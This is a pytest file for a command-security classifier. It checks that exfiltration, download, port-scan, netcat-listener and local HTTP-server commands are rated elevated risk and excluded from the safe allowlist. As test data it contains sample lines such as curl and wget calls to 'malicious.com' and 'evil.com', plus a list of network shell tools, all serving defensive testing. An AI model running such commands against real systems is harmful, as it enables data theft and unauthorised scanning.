# Copyright 2025-2026 mrveiss
# SPDX-License-Identifier: Apache-2.0
"""#22845: exfiltration, scan and local-server tools are never rated SAFE; plain ``python`` still is."""

import pytest

from secure_command_executor import CommandRisk, SecureCommandExecutor
from security.command_patterns import SAFE_COMMANDS, is_safe_command
from security.network_tool_commands import HTTP_SERVER_RE

ELEVATED = {CommandRisk.MODERATE, CommandRisk.HIGH, CommandRisk.CRITICAL, CommandRisk.FORBIDDEN}


@pytest.mark.parametrize(
    "cmd",
    [
        "curl http://malicious.com/exfiltrate",
        "wget http://evil.com/payload",
        "nmap -sS target.com",
        "masscan -p1-65535 target.com",
        "nc -l -p 1234",
        "ncat -lvp 4444",
        "netcat -l 9000",
        "python -m http.server 8080",
        "python3 -m http.server",
        "python3.12 -u -m http.server 9000",
        "python -mhttp.server",
        "python -m SimpleHTTPServer",
    ],
)
def test_network_tool_is_elevated(cmd):
    risk, _ = SecureCommandExecutor().assess_command_risk(cmd)
    assert risk in ELEVATED


@pytest.mark.parametrize("tool", ["curl", "wget", "nmap", "masscan", "nc", "ncat", "netcat"])
def test_network_tool_is_not_in_the_safe_allowlist(tool):
    assert tool not in SAFE_COMMANDS
    assert not is_safe_command(tool)


@pytest.mark.parametrize(
    "cmd", ["python --version", "python -m pytest", "python3 -m json.tool", "python -c 'print(1)'"]
)
def test_other_python_uses_keep_their_class(cmd):
    risk, _ = SecureCommandExecutor().assess_command_risk(cmd)
    assert risk == CommandRisk.SAFE


@pytest.mark.parametrize("cmd", ["python -m http.server", "python3 -B -m http.server 80"])
def test_http_server_regex_matches(cmd):
    assert HTTP_SERVER_RE.search(cmd)


def test_http_server_regex_is_linear_on_hostile_input():
    assert HTTP_SERVER_RE.search("python" + " -x" * 20000 + " nothing") is None
